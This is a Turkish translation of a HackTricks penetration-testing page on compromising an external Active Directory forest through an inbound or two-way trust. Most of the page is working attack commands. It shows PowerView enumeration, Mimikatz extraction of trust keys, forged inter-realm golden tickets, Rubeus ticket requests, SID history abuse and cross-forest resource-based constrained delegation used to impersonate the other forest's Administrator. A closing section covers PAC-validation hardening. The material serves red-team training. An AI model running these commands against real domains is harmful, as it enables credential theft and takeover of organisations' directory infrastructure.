# <span class="translation-source-anchor" id="external-forest-domain---oneway-inbound-or-bidirectional"></span>Harici Orman Etki Alanı - Tek Yönlü (Gelen) veya çift yönlü

{{#include ../../banners/hacktricks-training.md}}

Bu senaryoda harici etki alanı size güveniyor (veya her iki taraf da birbirine güveniyor); dolayısıyla bu etki alanında bir tür erişim elde edebilirsiniz.

## <span class="translation-source-anchor" id="enumeration"></span>Numaralandırma

Öncelikle **numaralandırma** yapıp **güveni** belirlemeniz gerekir:

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM

# Get name of DC of the other domain
Get-DomainComputer -Domain domain.external -Properties DNSHostName
dnshostname
-----------
dc.domain.external

# Groups that contain users outside of its domain and return its members
Get-DomainForeignGroupMember -Domain domain.external
GroupDomain             : domain.external
GroupName               : Administrators
GroupDistinguishedName  : CN=Administrators,CN=Builtin,DC=domain,DC=external
MemberDomain            : domain.external
MemberName              : S-1-5-21-3263068140-2042698922-2891547269-1133
MemberDistinguishedName : CN=S-1-5-21-3263068140-2042698922-2891547269-1133,CN=ForeignSecurityPrincipals,DC=domain,
                          DC=external

# Get name of the principal in the current domain member of the cross-domain group
ConvertFrom-SID S-1-5-21-3263068140-2042698922-2891547269-1133
DEV\External Admins

# Get members of the cros-domain group
Get-DomainGroupMember -Identity "External Admins" | select MemberName
MemberName
----------
crossuser

# Lets list groups members
## Check how the "External Admins" is part of the Administrators group in that DC
Get-NetLocalGroupMember -ComputerName dc.domain.external
ComputerName : dc.domain.external
GroupName    : Administrators
MemberName   : SUB\External Admins
SID          : S-1-5-21-3263068140-2042698922-2891547269-1133
IsGroup      : True
IsDomain     : True

# You may also enumerate where foreign groups and/or users have been assigned
# local admin access via Restricted Group by enumerating the GPOs in the foreign domain.

# Additional trust hygiene checks (AD RSAT / AD module)
Get-ADTrust -Identity domain.external -Properties SelectiveAuthentication,SIDFilteringQuarantined,SIDFilteringForestAware,TGTDelegation,ForestTransitive
```

> `SelectiveAuthentication`/`SIDFiltering*`, ormanlar arası kötüye kullanım yollarının (RBCD, SIDHistory) ek ön koşullar olmadan işe yarama olasılığını hızlıca görmenizi sağlar.<sup>[[2]](#references)</sup>

Önceki numaralandırmada, **harici etki alanının DC'sinde** **yönetici erişimine** sahip olan **`External Admins`** grubunda **`crossuser`** kullanıcısının bulunduğu tespit edildi.

## <span class="translation-source-anchor" id="initial-access"></span>İlk Erişim

Diğer etki alanında kullanıcınızın **özel** bir erişimi olup olmadığını **bulamadıysanız** , AD Metodolojisine geri dönüp **yetkisiz bir kullanıcıdan ayrıcalık yükseltmeyi** deneyebilirsiniz (örneğin kerberoasting):

`-Domain` parametresini kullanarak **Powerview işlevleriyle** **diğer etki alanını** şöyle **numaralandırabilirsiniz** :

```bash
Get-DomainUser -SPN -Domain domain_name.local | select SamAccountName
```


{{#ref}}
./
{{#endref}}

## <span class="translation-source-anchor" id="impersonation"></span>Kimliğe Bürünme

### <span class="translation-source-anchor" id="logging-in"></span>Oturum Açma

Harici etki alanına erişimi olan kullanıcıların kimlik bilgileriyle standart bir yöntem kullanarak şunlara erişebilmeniz gerekir:

```bash
Enter-PSSession -ComputerName dc.external_domain.local -Credential domain\administrator
```

### <span class="translation-source-anchor" id="sid-history-abuse"></span>SID Geçmişinin Kötüye Kullanılması

Orman güveni genelinde [**SID Geçmişini**](sid-history-injection.md) de kötüye kullanabilirsiniz.

Bir kullanıcı **bir ormandan diğerine** taşınır ve **SID Filtering etkin değilse**, **diğer ormandan bir SID eklemek** mümkün olur, ve güven ilişkisi **üzerinden** kimlik doğrulanırken bu **SID** , **kullanıcının belirtecine** **eklenir** .

> [!WARNING]
> Hatırlatma olarak, imzalama anahtarını şu komutla alabilirsiniz:
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.domain.local
> ```

Geçerli etki alanındaki kullanıcının kimliğine bürünen bir **TGT'yi** , **güvenilen** anahtarla **imzalayabilirsiniz** .

```bash
# Get a TGT for the cross-domain privileged user to the other domain
Invoke-Mimikatz -Command '"kerberos::golden /user:<username> /domain:<current domain> /SID:<current domain SID> /rc4:<trusted key> /target:<external.domain> /ticket:C:\path\save\ticket.kirbi"'

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.domain.external /domain:dc.domain.external /dc:dc.domain.external /ticket:C:\path\save\ticket.kirbi /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```

### <span class="translation-source-anchor" id="full-way-impersonating-the-user"></span>Kullanıcının kimliğine tam olarak bürünme yöntemi

```bash
# Get a TGT of the user with cross-domain permissions
Rubeus.exe asktgt /user:crossuser /domain:sub.domain.local /aes256:70a673fa756d60241bd74ca64498701dbb0ef9c5fa3a93fe4918910691647d80 /opsec /nowrap

# Get a TGT from the current domain for the target domain for the user
Rubeus.exe asktgs /service:krbtgt/domain.external /domain:sub.domain.local /dc:dc.sub.domain.local /ticket:doIFdD[...snip...]MuSU8= /nowrap

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.domain.external /domain:dc.domain.external /dc:dc.domain.external /ticket:doIFMT[...snip...]5BTA== /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```

### <span class="translation-source-anchor" id="cross-forest-rbcd-when-you-control-a-machine-account-in-the-trusting-forest-no-sid-filtering--selective-auth"></span>Güvenen ormanda bir makine hesabını kontrol ettiğinizde ormanlar arası RBCD (SID filtreleme / seçmeli kimlik doğrulama yok)

Yabancı asılınız (FSP), güvenen ormanda bilgisayar nesnelerine yazabilen bir gruba (ör. `Account Operators` veya özel bir sağlama grubu) erişmenizi sağlıyorsa, o ormandaki bir hedef ana bilgisayarda **Kaynak Tabanlı Kısıtlanmış Yetkilendirme** yapılandırabilir ve oradaki herhangi bir kullanıcının kimliğine bürünebilirsiniz:

```bash
# 1) From the trusted domain, create or compromise a machine account (MYLAB$) you control
# 2) In the trusting forest (domain.external), set msDS-AllowedToAct on the target host for that account
Set-ADComputer -Identity victim-host$ -PrincipalsAllowedToDelegateToAccount MYLAB$
# or with PowerView
Set-DomainObject victim-host$ -Set @{'msds-allowedtoactonbehalfofotheridentity'=$sidbytes_of_MYLAB}

# 3) Use the inter-forest TGT to perform S4U to victim-host$ and get a CIFS ticket as DA of the trusting forest
Rubeus.exe s4u /ticket:interrealm_tgt.kirbi /impersonate:EXTERNAL\Administrator /target:victim-host.domain.external /protocol:rpc
```

Bu yalnızca **SelectiveAuthentication devre dışıysa** ve **SID filtreleme** kontrol ettiğiniz SID'yi ayıklamıyorsa işe yarar. SIDHistory sahteciliğini önleyen bu hızlı yatay hareket yolu, güven ilişkisi incelemelerinde sıkça gözden kaçar.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="pac-validation-hardening"></span>PAC Doğrulamasını Güçlendirme

**CVE-2024-26248**/**CVE-2024-29056** için PAC imza doğrulama güncellemeleri, ormanlar arası biletlerde imzalama zorunluluğu getirir. **Uyumluluk modunda**, sahte etki alanları arası PAC/SIDHistory/S4U yolları, yamalanmamış DC’lerde hâlâ çalışabilir. **Zorlama modunda**, hedef ormanın güven anahtarına da sahip olmadığınız sürece, orman güveni üzerinden geçen imzasız veya değiştirilmiş PAC verileri reddedilir. Kayıt defteri geçersiz kılmaları (`PacSignatureValidationLevel`, `CrossDomainFilteringLevel`), kullanılabilir oldukları sürece bu korumayı zayıflatabilir.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Microsoft KB5037754 – CVE-2024-26248 ve CVE-2024-29056 için PAC doğrulama değişiklikleri](https://support.microsoft.com/en-au/topic/how-to-manage-pac-validation-changes-related-to-cve-2024-26248-and-cve-2024-29056-6e661d4f-799a-4217-b948-be0a1943fef1)
- [2] [MS-PAC belirtimi – SID filtreleme ve taleplerin dönüştürülmesine ilişkin ayrıntılar](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/55fc19f2-55ba-4251-8a6a-103dd7c66280)

{{#include ../../banners/hacktricks-training.md}}
